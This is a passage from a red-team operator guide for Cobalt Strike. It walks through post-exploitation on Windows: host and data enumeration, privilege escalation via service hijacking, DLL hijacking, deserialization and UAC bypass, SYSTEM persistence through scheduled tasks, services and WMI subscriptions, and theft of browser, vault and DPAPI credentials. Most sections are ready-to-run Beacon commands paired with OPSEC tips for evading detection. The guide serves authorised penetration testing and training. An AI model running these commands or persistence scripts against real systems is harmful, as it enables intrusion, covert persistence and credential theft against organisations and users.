| `psinject [pid] [arch] [cmd]` | Unmanaged PowerShell injected into an existing process. Runs in that user's context. |


- [ ] Import an external PowerShell script (path is local to the operator machine)

```bash
powershell-import C:\Tools\PowerView.ps1
```

- [ ] Run an imported cmdlet without `powershell.exe`

```bash
powerpick Get-Domain
```

- [ ] Run a cmdlet in another user's process context

```bash
psinject [pid] x64 Get-Domain
```


Beacon can only hold one imported script at a time. Importing a new script replaces the previous one.


#### 6.14.2 .NET Assemblies


The `execute-assembly` command loads the CLR into a temporary process via a reflective DLL and runs a .NET Framework assembly from memory. Only .NET Framework assemblies are supported (not .NET Core).


- [ ] Run Seatbelt for host enumeration

```bash
execute-assembly C:\Tools\Seatbelt.exe -group=system
```


#### 6.14.3 Beacon Object Files


BOFs are C programs compiled without linking. Beacon acts as the linker/loader and executes the BOF inline; no new process, no injection. Community projects like TrustedSec's Situational Awareness BOF expose custom commands via Aggressor scripts.


- [ ] Execute a raw BOF directly

```bash
inline-execute C:\Tools\bof.o [args]
```

- [ ] Use a BOF-backed command (e.g., SA BOF `ipconfig`)

```bash
ipconfig
```


#### OPSEC


- `powershell` spawns `powershell.exe`: heavily monitored. Prefer `powerpick` or BOF alternatives.
- `execute-assembly` is fork & run: it spawns a process and loads the CLR, which is detectable via `.NET assembly load` ETW events.
- BOFs run inline and produce no child process, but a crash kills the Beacon. Validate BOFs in a lab first.
- Imported PowerShell scripts are hosted on a built-in web server and fetched during execution; this generates a network request from the target to the team server.


### 6.15 Host Enumeration with Seatbelt


**Seatbelt** is a C# tool that collects host security configuration data: OS info, AV products, AppLocker status, LAPS, PowerShell logging, audit policies, .NET versions, firewall rules, and web proxy settings.


#### Methodology


- [ ] Run Seatbelt system enumeration group

```bash
execute-assembly C:\Tools\Seatbelt.exe -group=system
```

- [ ] Check for AV/EDR products

```bash
execute-assembly C:\Tools\Seatbelt.exe AntiVirus
```


#### 6.15.1 Web Proxy Implications


If Seatbelt reveals a web proxy, HTTP(S) C2 faces several challenges:


| Challenge | Impact |
| --- | --- |
| Web categorization | Domains in blocked categories (gambling, social media) become unusable for C2. Obtain pre-categorized domains or request category changes. |
| HTTPS offloading | Organizations with internal PKI decrypt, inspect, and re-encrypt HTTPS traffic. C2 content becomes visible to the proxy. |
| Content filtering / AV | Proxy can scan HTTP(S) payloads and block file types like `.exe`, `.dll`, `.ps1`. |
| Authentication | Proxy may require AD authentication (NTLM/Kerberos). SYSTEM-context Beacons (computer accounts) often cannot authenticate, breaking HTTP(S) C2. |


### 6.16 Data Hunting


Locating sensitive data is a primary post-exploitation objective. Target file shares and databases for documents, credentials, PII, and financial records.


#### 6.16.1 File Shares


- [ ] Enumerate accessible shares on the domain

```powershell
powerpick Find-DomainShare -CheckShareAccess
```

- [ ] Search shares for files with interesting extensions

```powershell
powerpick Find-InterestingDomainShareFile -Include *.doc*, *.xls*, *.csv, *.ppt*
```

- [ ] Read the first lines of a discovered file

```powershell
powerpick gc \\server\share$\export.csv | select -first 5
```


#### 6.16.2 Databases


PowerUpSQL provides cmdlets for SQL Server discovery and data extraction.


- [ ] Find accessible SQL instances and search for sensitive columns

```powershell
powerpick Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "email,address,credit,card" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

- [ ] Query tables across SQL links

```powershell
powerpick Get-SQLQuery -Instance "[linked-sql-target],1433" -Query "select * from openquery(""[sql-target]"", 'select * from information_schema.tables')"
```

- [ ] Sample data from a discovered table (non-correlatable columns only)

```powershell
powerpick Get-SQLQuery -Instance "[linked-sql-target],1433" -Query "select * from openquery(""[sql-target]"", 'select top 5 first_name from master.dbo.employees')"
```


#### OPSEC


- Never extract multiple correlatable columns together (e.g., name + SSN + credit card). Sample individual columns that are meaningless in isolation.
- `Get-SQLColumnSampleDataThreaded` only searches directly accessible instances; it does not traverse SQL links. Use `Get-SQLQuery` with `openquery` for linked servers.
- File share enumeration generates SMB traffic to many hosts. Run during business hours to blend with normal activity.


## 7. Privilege Escalation


### 7.1 Overview


Privilege escalation (TA0004) is the tactic by which adversaries exploit vulnerabilities or misconfigurations to gain higher privileges on a compromised system. It is often a prerequisite for credential access and lateral movement, especially after initial access as a standard user.


Three account groups are relevant to privilege escalation on Windows.


| Account Group | Description |
| --- | --- |
| Standard Users | Low-privilege accounts without permissions to access or modify anything outside their own files. |
| Local Administrators | Members of the local `Administrators` group with Full Control over most objects on the computer (directories, files, services). |
| Service Accounts | Built-in accounts used by the Service Control Manager (SCM) to run Windows services. |


#### 7.1.1 Service Accounts


| Account | Local Privileges | Network Authentication |
| --- | --- | --- |
| `NT AUTHORITY\LOCAL SERVICE` | Minimum privileges | Anonymous credentials |
| `NT AUTHORITY\NETWORK SERVICE` | Minimum privileges | Computer account credentials |
| `NT AUTHORITY\SYSTEM` | Full Control (sometimes exceeds Administrators) | Computer account credentials |


These accounts are not recognized by the security subsystem and do not appear in `net user` output. Their privileges derive from **User Rights Assignments** rather than local group membership.


#### 7.1.2 User Rights Assignments


| Category | Description | Example |
| --- | --- | --- |
| Logon Rights | Control how and where an account can log in | `SeBatchLogonRight` allows batch-queue logon via Task Scheduler |
| Privileges | Control access to objects, can override explicit permissions | `SeBackupPrivilege` allows reading any file regardless of ACL |


Certain privileges are directly abusable for SYSTEM access. `SeImpersonatePrivilege`, commonly held by web and SQL server service accounts, is a well-known example.


### 7.2 Windows Services


Windows services are applications that typically start automatically at boot and run in the background. They manage core OS functionality (Defender, Firewall, Windows Update) and third-party applications. Services represent one of the largest attack surfaces for privilege escalation because they frequently run as SYSTEM.


| Property | Description |
| --- | --- |
| Binary Path | Path to the service executable. Windows services are usually in `C:\Windows\System32`; third-party in `C:\Program Files`. |
| Startup Type | `Automatic`, `Automatic (Delayed)`, `Manual`, or `Disabled`. |
| Service Status | `Running`, `Stopped`, `StartPending`, or `StopPending`. |
| Log On As | The user account the service runs as (e.g., `LocalSystem`). |
| Dependencies | Other services this service depends on (or that depend on it). Important for assessing impact of manipulation. |


Services themselves (not just their binaries) have ACLs controlling which users can modify, start, or stop them. Some sensitive services like Windows Defender cannot be stopped even by administrators; others may have weak permissions exploitable for privilege escalation.


#### Methodology


- [ ] Enumerate all services with Cobalt Strike

```powershell
beacon> sc_enum
```

- [ ] List service names and binary paths via WMI

```powershell
beacon> run wmic service get name, pathname
```

- [ ] Query a specific service configuration

```powershell
beacon> run sc qc ServiceName
```

- [ ] Run SharpUp to audit for common service misconfigurations

```powershell
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit
```


#### OPSEC


- Stopping/starting services generates event logs (7036, 7045) — avoid unnecessary service restarts; prefer waiting for a reboot when possible.
- Standard users cannot stop or start services by default — exploitation may require waiting for a system reboot.


### 7.3 Unquoted Service Paths


**Unquoted service path** exploitation (T1574.009) occurs when a service binary path contains spaces and is not enclosed in quotation marks. `CreateProcess` interprets spaces in unquoted paths as terminators, attempting multiple candidate paths before finding the real executable.


For example, the unquoted path `C:\Program Files\Bad Windows Service\Service Executable\BadWindowsService.exe` is interpreted as the following candidates in order:


| Order | Candidate Path |
| --- | --- |
| 1 | `C:\Program.exe` |
| 2 | `C:\Program Files\Bad.exe` |
| 3 | `C:\Program Files\Bad Windows.exe` |
| 4 | `C:\Program Files\Bad Windows Service\Service.exe` |
| 5 | `C:\Program Files\Bad Windows Service\Service Executable\BadWindowsService.exe` |


Exploitation requires two conditions: (1) the service path is unquoted and contains spaces, and (2) the adversary has write access to a directory that allows dropping a binary at a candidate path before the legitimate one.


#### Methodology


- [ ] Identify unquoted service paths with SharpUp

```powershell
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit UnquotedServicePath
```

- [ ] Verify write access to a candidate directory

```powershell
beacon> cacls "C:\Program Files\Bad Windows Service"
```

- [ ] Upload a service binary payload to the writable location

```powershell
beacon> cd C:\Program Files\Bad Windows Service
beacon> upload C:\Payloads\dns_x64.svc.exe
beacon> mv dns_x64.svc.exe Service.exe
```

- [ ] Restart the service to trigger execution

```powershell
beacon> sc_stop BadWindowsService
beacon> sc_start BadWindowsService
```

- [ ] Connect to the new Beacon (if using TCP)

```powershell
beacon> connect localhost 4444
```


#### OPSEC


- Service payloads must be `.svc.exe` binaries — they need to interact with the Service Control Manager or the service will crash.
- Overwriting a path like `C:\Program.exe` is highly visible — prefer deeper path candidates closer to the legitimate binary.
- Clean up by deleting the dropped binary and restarting the service with its legitimate executable after obtaining access.


### 7.4 PATH Environment Variable Hijacking


**PATH variable hijacking** (T1574.007) occurs when directories writable by standard users appear in the system `PATH` before core Windows directories. Software installers frequently prepend their own paths, and directories created in the system root (`C:\`) are writable by standard users by default.


The `PATH` variable is constructed from two registry locations.


| Scope | Registry Key | Writable By |
| --- | --- | --- |
| User | `HKCU\Environment` | Current user |
| Machine | `HKLM\System\CurrentControlSet\Control\Session Manager\Environment` | Administrators only |


User processes use the concatenation of Machine + User paths. System processes use only the Machine path. When a program references an executable by relative name (e.g., `timeout`), Windows searches each `PATH` directory in order until it finds a match.


#### Methodology


- [ ] Inspect the PATH variable for non-default directories

```powershell
beacon> env
```

- [ ] Check permissions on suspicious directories using `cacls`

```powershell
beacon> cacls C:\Python313\Scripts\
```

- [ ] Identify which executables the target service calls by relative name (reverse the binary with Ghidra, IDA Free, dotPeek, or dnSpy).
- [ ] Drop a payload with the same filename into the writable directory

```powershell
beacon> cd C:\Python313\Scripts
beacon> upload C:\Payloads\dns_x64.exe
beacon> mv dns_x64.exe timeout.exe
```


#### 7.4.1 CACLS Permission Key


| Letter | Permission |
| --- | --- |
| `F` | Full Control |
| `C` | Read, Write, Execute, Delete |
| `R` | Read and Execute |
| `W` | Write |


#### OPSEC


- Dropping executables into shared directories affects all users on the system — scope the impact and clean up promptly.
- Hijacking common binaries (e.g., `cmd.exe`) via PATH alone may not work because `CreateProcess` searches the current working directory and `System32` before PATH entries.


### 7.5 Search Order Hijacking


**Search order hijacking** (T1574.008) exploits the order in which Windows APIs resolve executable paths. Different APIs follow different search orders, and an adversary who can write to a higher-priority directory can intercept execution.


| Search Order | Directory |
| --- | --- |
| 1 | The executing directory (where the calling binary resides) |
| 2 | The current working directory |
| 3 | The System32 directory |
| 4 | The 16-bit System directory |
| 5 | The Windows directory |
| 6 | Directories in the PATH variable |


The `WinExec` API follows this order. `CreateProcess` behavior varies: if `lpApplicationName` is provided, only the current working directory is searched (defaulting to `C:\Windows\System32` for services). If only `lpCommandLine` is set, the full search order applies. The .NET `Process` class calls either `ShellExecuteEx` or `CreateProcess` depending on parameters.


#### Methodology


- [ ] Identify the service binary's executing directory

```powershell
beacon> sc_enum
```

- [ ] Check if the executing directory is writable

```powershell
beacon> cacls "C:\Program Files\Bad Windows Service\Service Executable"
```

- [ ] Drop a payload named after the target executable (e.g., `cmd.exe`) into the executing directory

```powershell
beacon> cd C:\Program Files\Bad Windows Service\Service Executable
beacon> upload C:\Payloads\dns_x64.exe
beacon> mv dns_x64.exe cmd.exe
```


#### OPSEC


- Dropping `cmd.exe` in an application directory will intercept all calls from that binary — verify the application's behavior before deploying.
- The executing directory takes precedence over System32, making it the strongest hijack point if writable.


### 7.6 Weak Service Permissions


Service ACLs may grant standard users the ability to reconfigure a service. If a user has `ChangeConfig`, `Start`, and `Stop` rights, they can point the service at a different binary entirely. This does not require modifying any files on disk — only the service configuration in the registry.


#### Methodology


- [ ] Identify modifiable services with SharpUp

```powershell
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit ModifiableServices
```

- [ ] Inspect service ACLs with PowerShell

```powershell
beacon> powershell-import C:\Tools\Get-ServiceAcl.ps1
beacon> powershell Get-ServiceAcl -Name VulnService2 | select -expand Access
```

- [ ] Reconfigure the service binary path

```powershell
beacon> upload C:\Payloads\tcp-local_x64.svc.exe
beacon> run sc config VulnService2 binPath= C:\Temp\tcp-local_x64.svc.exe
```

- [ ] Restart the service and connect

```powershell
beacon> run sc stop VulnService2
beacon> run sc start VulnService2
beacon> connect localhost 4444
```

- [ ] Restore the original binary path after obtaining access

```powershell
beacon> run sc config VulnService2 binPath= \"\"C:\Program Files\Vulnerable Services\Service 2.exe\"\"
```


#### 7.6.1 Weak Registry Permissions


Service configuration is stored in `HKLM\SYSTEM\CurrentControlSet\Services`. If a weak ACE is granted on a service's registry key, an adversary can modify the binary path or add additional keys like the `Performance` subkey (discovered by Clement Labro), which points to a monitoring DLL and can be added without interfering with normal service operation (T1574.011).


- [ ] Check registry ACLs on a service key

```powershell
beacon> powerpick Get-Acl -Path HKLM:\SYSTEM\CurrentControlSet\Services\BadWindowsService | fl
```

- [ ] Reconfigure the service via registry (using Cobalt Strike's `sc_config`)

```powershell
beacon> sc_stop BadWindowsService
beacon> sc_config BadWindowsService C:\Path\to\Payload.exe 0 2
beacon> sc_start BadWindowsService
```


#### OPSEC


- The space after `binPath=` in `sc config` is mandatory — omitting it causes a silent failure.
- Changing a service binary path is logged (event ID 7040) — restore the original path immediately after exploitation.
- When restoring a quoted path, escape the quotes properly to avoid introducing an unquoted service path vulnerability.


### 7.7 Weak Service Binary Permissions


When the service binary itself has a weak ACE (e.g., `Modify` or `Full Control` for `BUILTIN\Users`), the adversary can overwrite it directly with a payload (T1574.010). The weak ACE may be set explicitly on the binary or inherited from its parent directory.


#### Methodology


- [ ] Check permissions on the service binary

```powershell
beacon> cacls "C:\Program Files\Vulnerable Services\Service Executable\BadWindowsService.exe"
```

- [ ] Back up the original binary before overwriting

```powershell
beacon> download BadWindowsService.exe
```

- [ ] Stop the service (the binary cannot be overwritten while running)

```powershell
beacon> sc_stop BadWindowsService
```

- [ ] Upload the payload as the service binary name

```powershell
beacon> upload C:\Payloads\BadWindowsService.exe
```

- [ ] Start the service and connect

```powershell
beacon> sc_start BadWindowsService
beacon> connect localhost 4444
```


#### OPSEC


- This is destructive — the original binary is completely replaced. Always download a backup first.
- The binary cannot be replaced while the service is running (error 32: file in use). The service must be stopped first, which requires appropriate permissions or a reboot.


### 7.8 DLL Search Order Hijacking


**DLL search order hijacking** (T1574.001) exploits the fact that applications reference DLLs by name rather than full path. Windows resolves the location using a defined search order, and an adversary who can place a malicious DLL higher in that order gains code execution in the context of the loading process.


| Search Order | Directory |
| --- | --- |
| 1 | The executing directory |
| 2 | The System32 directory |
| 3 | The 16-bit System directory |
| 4 | The Windows directory |
| 5 | The current working directory |
| 6 | Directories in the PATH variable |


If a service loads a DLL via `LoadLibrary` with a relative path, and the executing directory is writable, an adversary can drop a Beacon DLL there. The DLL will be found before the legitimate copy in a lower-priority directory (such as one in the PATH).


#### Methodology


- [ ] Identify the service's executing directory and verify the DLL is not already present there

```powershell
beacon> ls "C:\Program Files\Bad Windows Service\Service Executable"
```

- [ ] Determine where the DLL is actually loaded from by checking the PATH

```powershell
beacon> env
```

- [ ] Verify write access to the executing directory

```powershell
beacon> cacls "C:\Program Files\Bad Windows Service\Service Executable"
```

- [ ] Upload a Beacon DLL payload with the target DLL name

```powershell
beacon> cd C:\Program Files\Bad Windows Service\Service Executable
beacon> upload C:\Payloads\dns_x64.dll
beacon> mv dns_x64.dll BadDll.dll
```


#### OPSEC


- DLL hijacking does not require stopping the service if the DLL is loaded dynamically on a loop — the hijacked DLL is picked up on the next `LoadLibrary` call.
- Use Process Monitor (procmon) or API Monitor during reconnaissance to identify which DLLs a process attempts to load and from where.
- Reverse the target application with Ghidra, IDA Free, dotPeek, or dnSpy to understand its DLL loading behavior before deploying.


### 7.9 Software Vulnerabilities


Applications running in an elevated context may contain traditional vulnerabilities (T1068) such as buffer overflows, format strings, command injection, or deserialization of untrusted data. Exploiting these from a user context results in privilege escalation.


A common example is .NET deserialization: if a service reads and deserializes data from an untrusted location (e.g., `C:\Temp\data.bin`) using `BinaryFormatter`, an adversary can craft a malicious blob that executes code upon deserialization.


#### Methodology


- [ ] Generate a deserialization payload with ysoserial.net

```powershell
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "powershell -nop -ep bypass -enc <BASE64>" -o raw --outputpath=C:\Payloads\data.bin
```

- [ ] Upload the payload to the expected input location

```powershell
beacon> cd C:\Temp
beacon> upload C:\Payloads\data.bin
```


#### OPSEC


- Deserialization exploits execute code inline within the vulnerable process — a crash may alert defenders.
- Review the application binary with Ghidra, IDA Free, dotPeek, or dnSpy to confirm the vulnerability before deploying a payload.


### 7.10 UAC Bypass


**User Account Control** (UAC) is a defense-in-depth feature that gates access to high integrity levels. Even local administrators run at medium integrity by default. Administrative actions require explicit consent through a UAC prompt to elevate to high integrity. **Mandatory Integrity Control** (MIC) enforces four levels: low, medium, high, and system.


| Integrity Level | Description |
| --- | --- |
| Low | Sandboxed processes (e.g., browser tabs) |
| Medium | Default for all user processes, including local administrators |
| High | Elevated administrator context (post-UAC consent) |
| System | OS kernel and core services |


A UAC bypass (T1548.002) allows a medium-integrity process to spawn a high-integrity process without triggering a consent prompt. Cobalt Strike provides two mechanisms for this.


| Command | Syntax | Purpose |
| --- | --- | --- |
| `elevate` | `elevate [exploit] [listener]` | Spawns a new Beacon session in high integrity |
| `runasadmin` | `runasadmin [exploit] [command] [args]` | Runs any arbitrary command in high integrity |


#### 7.10.1 Available Exploits


| Name | Type | Description |
| --- | --- | --- |
| `uac-schtasks` | Both | Bypass via `schtasks.exe` (SilentCleanup) |
| `uac-token-duplication` | Both | Bypass via token duplication |
| `uac-cmstplua` | Elevator | Bypass via CMSTPLUA COM interface |
| `uac-eventvwr` | Elevator | Bypass via `eventvwr.exe` |
| `uac-wscript` | Elevator | Bypass via `wscript.exe` |
| `svc-exe` | Exploit | Get SYSTEM via service executable |
| `ms14-058` | Exploit | TrackPopupMenu Win32k NULL pointer dereference |
| `ms15-051` | Exploit | ClientCopyImage Win32k exploit |
| `ms16-016` | Exploit | mrxdav.sys WebDAV LPE |
| `ms16-032` | Elevator | Secondary Logon handle privilege escalation |


#### Methodology


- [ ] Verify current integrity level

```powershell
beacon> shell whoami /groups
```

- [ ] List available elevate exploits

```powershell
beacon> elevate
```

- [ ] List available runasadmin elevators

```powershell
beacon> runasadmin
```

- [ ] Spawn a high-integrity Beacon via UAC bypass

```powershell
beacon> elevate uac-schtasks tcp-local
```

- [ ] Run an arbitrary command as admin

```powershell
beacon> runasadmin uac-cmstplua powershell -nop -w hidden -enc <BASE64>
```


#### OPSEC


- UAC bypasses that write to disk (e.g., schtasks-based) leave artifacts — prefer COM-based bypasses like `uac-cmstplua` when available.
- High integrity is required for credential dumping, so a UAC bypass is often the first step after gaining local admin group membership.
- Operators can add custom UAC bypasses via Aggressor scripts, supporting PowerShell, .NET, reflective DLL, and BOF implementations.


## 8. Elevated Persistence


After achieving privileged access on a host, a second round of persistence ensures that level of access survives reboots, patches, or mitigation of the original elevation vector. These techniques run payloads as SYSTEM without requiring re-exploitation.


### 8.1 Scheduled Tasks


The Windows Task Scheduler can execute tasks as **SYSTEM** via XML task definitions. A boot trigger fires when the machine starts, re-establishing elevated access automatically.


| XML Element | Purpose |
| --- | --- |
| `` | Fires when the computer boots |
| `NT AUTHORITY\SYSTEM` | Runs the task as SYSTEM |
| `HighestAvailable` | Requests maximum privileges |
| `true` | Hides the task from the default Task Scheduler view |
| `true` | Permits manual trigger for testing |


#### Methodology


- [ ] Create an XML task definition with a boot trigger running as SYSTEM

```xml
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <BootTrigger>
      <Enabled>true</Enabled>
    </BootTrigger>
  </Triggers>
  <Principals>
    <Principal>
      <UserId>NT AUTHORITY\SYSTEM</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
  </Settings>
  <Actions>
    <Exec>
      <Command>C:\Windows\System32\beacon_x64.exe</Command>
    </Exec>
  </Actions>
</Task>
```

- [ ] Upload the payload to the target

```bash
cd C:\Windows\System32
upload C:\Payloads\beacon_x64.exe
```

- [ ] Register the scheduled task from the XML definition

```bash
schtaskscreate \Beacon XML CREATE
```


#### OPSEC


- Scheduled task creation generates event ID `4698` in the Security log — use a task name that blends with legitimate system tasks.
- Dropping an EXE into `C:\Windows\System32` is noisy — consider using a less-monitored directory or a DLL-based payload loaded by a legitimate binary.


### 8.2 Windows Services


Creating a custom Windows service provides SYSTEM-level persistence that starts automatically on boot. Unlike hijacking an existing service for privilege escalation, a new service avoids breaking legitimate functionality.


| Parameter | Value | Description |
| --- | --- | --- |
| `START_TYPE` | `2` (AUTO_START) | Service starts automatically on boot |
| `SERVICE_TYPE` | `10` (WIN32_OWN) | Runs in its own process |
| `ERROR_CONTROL` | `0` (IGNORE) | Boot continues if the service fails |
| `SERVICE_START_NAME` | `LocalSystem` | Runs as SYSTEM by default |


The payload must be a **service executable** (SVC EXE) that implements the Service Control Manager interface. A standard EXE will be killed by SCM after roughly 30 seconds.


#### Methodology


- [ ] Upload and rename the service payload

```bash
cd C:\Windows\System32\
upload C:\Payloads\beacon_x64.svc.exe
mv beacon_x64.svc.exe debug_svc.exe
```

- [ ] Create the service with auto-start and a believable name

```bash
sc_create dbgsvc "Debug Service" C:\Windows\System32\debug_svc.exe "Windows Debug Service" 0 2 3
```

- [ ] Verify the service configuration

```bash
sc_qc dbgsvc
```

- [ ] Alternative: use SharPersist to create the service and then set it to auto-start: Set the start type to automatic

```bash
execute-assembly C:\Tools\SharPersist\SharPersist.exe -t service -c "C:\Windows\legit-svc.exe" -n "legit-svc" -m add
```


```bash
run sc config "legit-svc" start= auto
```



   After reboot, connect to the service beacon (if using a bind payload):
    ```bash
connect localhost 4444
```



#### OPSEC


- Service creation generates event IDs `7045` (System) and `4697` (Security) — use a display name and description that matches the environment.
- Services running from `System32` may receive extra scrutiny — consider placing the binary in a path used by legitimate third-party software.
- A service that immediately stops after boot may appear suspicious — bind payloads (TCP/SMB) that wait for connections behave more like real services.


### 8.3 WMI Event Subscriptions


**WMI event subscriptions** provide fileless, SYSTEM-level persistence that survives reboots. Three WMI objects are stored in the WMI repository and trigger arbitrary actions when system events occur. This technique was popularized by Matt Graeber's research on abusing WMI for persistent backdoors.


| WMI Component | Class | Role |
| --- | --- | --- |
| Event Filter | `__EventFilter` | WQL query that matches on a trigger event |
| Event Consumer | `CommandLineEventConsumer` or `ActiveScriptEventConsumer` | Action to execute when the filter triggers |
| Binding | `__FilterToConsumerBinding` | Links a filter to a consumer |


#### 8.3.1 WQL Query Types


WMI queries come in two forms. **Instance queries** return a snapshot of current state. **Event queries** fire when a future event matches a filter within a polling interval.


| Query Type | Syntax | Example |
| --- | --- | --- |
| Instance | `SELECT [prop] FROM [class] WHERE [constraint]` | `SELECT * FROM Win32_Process WHERE Name = 'notepad.exe'` |
| Event | `SELECT [prop] FROM [intrinsic class] WITHIN [interval] WHERE [constraint]` | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'` |


#### 8.3.2 Consumer Types


| Consumer Class | Payload Method |
| --- | --- |
| `CommandLineEventConsumer` | Executes an OS command line |
| `ActiveScriptEventConsumer` | Executes embedded VBScript or JScript |


#### 8.3.3 Useful Event Triggers


| Trigger | WQL Filter |
| --- | --- |
| Process start | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'` |
| Workstation locked (4800) | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_NTLogEvent' AND TargetInstance.EventCode = '4800'` |
| Firewall packet drop (5152) | `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_NTLogEvent' AND TargetInstance.EventCode = '5152'` |


The firewall drop trigger is particularly useful for on-demand remote activation: enable the Audit Filtering Platform Packet Drop policy on the target, then trigger the payload by sending a packet to a specific dropped port.


#### Methodology


- [ ] Create a permanent WMI event subscription using PowerLurk

```bash
cd C:\Windows
upload C:\Payloads\dns_x64.exe
powershell-import C:\Tools\PowerLurk.ps1
powershell Register-MaliciousWmiEvent -EventName WmiBackdoor -PermanentCommand "C:\Windows\dns_x64.exe" -Trigger ProcessStart -ProcessName notepad.exe
```

- [ ] Verify the subscription was created

```powershell
Get-WmiEvent -Name WmiBackdoor
```

- [ ] Alternative: create the subscription manually with PowerShell (filter, consumer, and binding): Create the consumer

```powershell
$filterArgs = @{
  EventNamespace = 'root/cimv2'
  Name = "Test Filter"
  Query = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'"
  QueryLanguage = 'WQL'
}
$filter = Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments $filterArgs
```


```powershell
$consumerArgs = @{
  Name = "Test Consumer"
  CommandLineTemplate = "%COMSPEC% /c C:\Windows\dns_x64.exe"
}
$consumer = Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments $consumerArgs
```

- [ ] Bind the filter to the consumer

```powershell
$filterToConsumerArgs = @{
  Filter = $filter
  Consumer = $consumer
}
Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments $filterToConsumerArgs
```



   Remove the subscription when no longer needed:
    ```powershell
Get-WmiEvent -Name WmiBackdoor | Remove-WmiObject
```



#### 8.3.4 Complete WMI Subscription Script


- [ ] Full manual WMI event subscription (filter + consumer + binding)

```powershell
# Create the event filter
$filterArgs = @{
  EventNamespace = 'root/cimv2'
  Name = "Test Filter"
  Query = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'"
  QueryLanguage = 'WQL'
}
$filter = Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments $filterArgs

# Create the command-line consumer
$consumerArgs = @{
  Name = "Test Consumer"
  CommandLineTemplate = "%COMSPEC% /c C:\Windows\dns_x64.exe"
}
$consumer = Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments $consumerArgs

# Bind the filter to the consumer
$filterToConsumerArgs = @{
  Filter = $filter
  Consumer = $consumer
}
Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments $filterToConsumerArgs

# Verify
Get-WmiObject -Namespace root/subscription -Class __FilterToConsumerBinding

# Cleanup (when no longer needed)
Get-WmiEvent -Name "Test Filter" | Remove-WmiObject
```


#### OPSEC


- Permanent WMI subscriptions are stored in `C:\Windows\System32\wbem\Repository` — defenders can enumerate them with `Get-WMIObject -Namespace root\subscription -Class __FilterToConsumerBinding`.
- Sysmon event ID `19/20/21` detects WMI filter, consumer, and binding creation respectively.
- PowerLurk uses `Win32_ProcessStartTrace` which is an intrinsic event class — it does not require a `WITHIN` polling interval and triggers faster than extrinsic queries.
- Temporary event registrations (`Register-WmiEvent`) are process-scoped and do not persist — they are useful only for testing filters before deploying permanent subscriptions.


## 9. Credential Access


**Credential Access** [TA0006] covers techniques for stealing authentication material: plaintext passwords, NTLM hashes, Kerberos keys, and tickets. Legitimate credentials are less suspicious than exploits and often grant broader access across the domain.


Some techniques run as a standard user; others require local admin or SYSTEM. Domain-level credential extraction (DCSync) is covered in Domain Dominance.


### 9.1 Credentials from Web Browsers


Chromium-based browsers encrypt saved passwords with DPAPI and store them in a local SQLite database [T1555.003]. If a user has saved credentials for web applications, an attacker can read and decrypt them without elevation.


| Browser | Database Path |
| --- | --- |
| Chrome | `%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data` |
| Edge | `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data` |
| Other Chromium | `%LOCALAPPDATA%\\\User Data\Default\Login Data` |


#### Methodology


- [ ] Dump saved browser logins with SharpChrome (medium integrity)

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpChrome\bin\Release\SharpChrome.exe logins
```


#### OPSEC


- SharpChrome reads the SQLite database directly on disk; no handle to LSASS required.
- Executes in the context of the current user; no elevation needed.


### 9.2 Windows Credential Manager


Windows Credential Manager stores credentials saved by applications such as `mstsc` (Remote Desktop) [T1555.004]. Two vaults exist: **Web Credentials** (browser) and **Windows Credentials** (RDP, SMB, etc.). The credential blobs are DPAPI-encrypted with the user's master key.


#### Methodology


- [ ] Enumerate saved credentials with `vaultcmd`

```powershell
run vaultcmd /listcreds:"Windows Credentials" /all
```

- [ ] Alternative enumeration with Seatbelt

```powershell
execute-assembly C:\Tools\Seatbelt\Seatbelt\bin\Release\Seatbelt.exe WindowsVault
```

- [ ] Decrypt credential blobs with SharpDPAPI (uses MS-BKRP via `/rpc` to ask the DC for the master key)

```powershell
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe credentials /rpc
```


The `/rpc` flag uses the Microsoft BackupKey Remote Protocol to have the domain controller decrypt the AES master key. This works because DCs retain a backup copy of each user's DPAPI master key. If cached keys are already available, `/rpc` is not needed.


#### OPSEC


- Works from medium integrity; no elevation required.
- The `/rpc` method generates network traffic to the DC but avoids touching LSASS.


### 9.3 Scheduled Task Credentials


Scheduled tasks configured to run as a specific user store DPAPI-encrypted credential blobs under the SYSTEM profile. With local admin access, these can be decrypted to recover plaintext passwords.


#### Methodology


- [ ] List credential blobs stored by scheduled tasks

```powershell
ls C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials
```

- [ ] Identify the master key GUID for a credential blob

```powershell
mimikatz dpapi::cred /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\<BLOB_FILE>
```

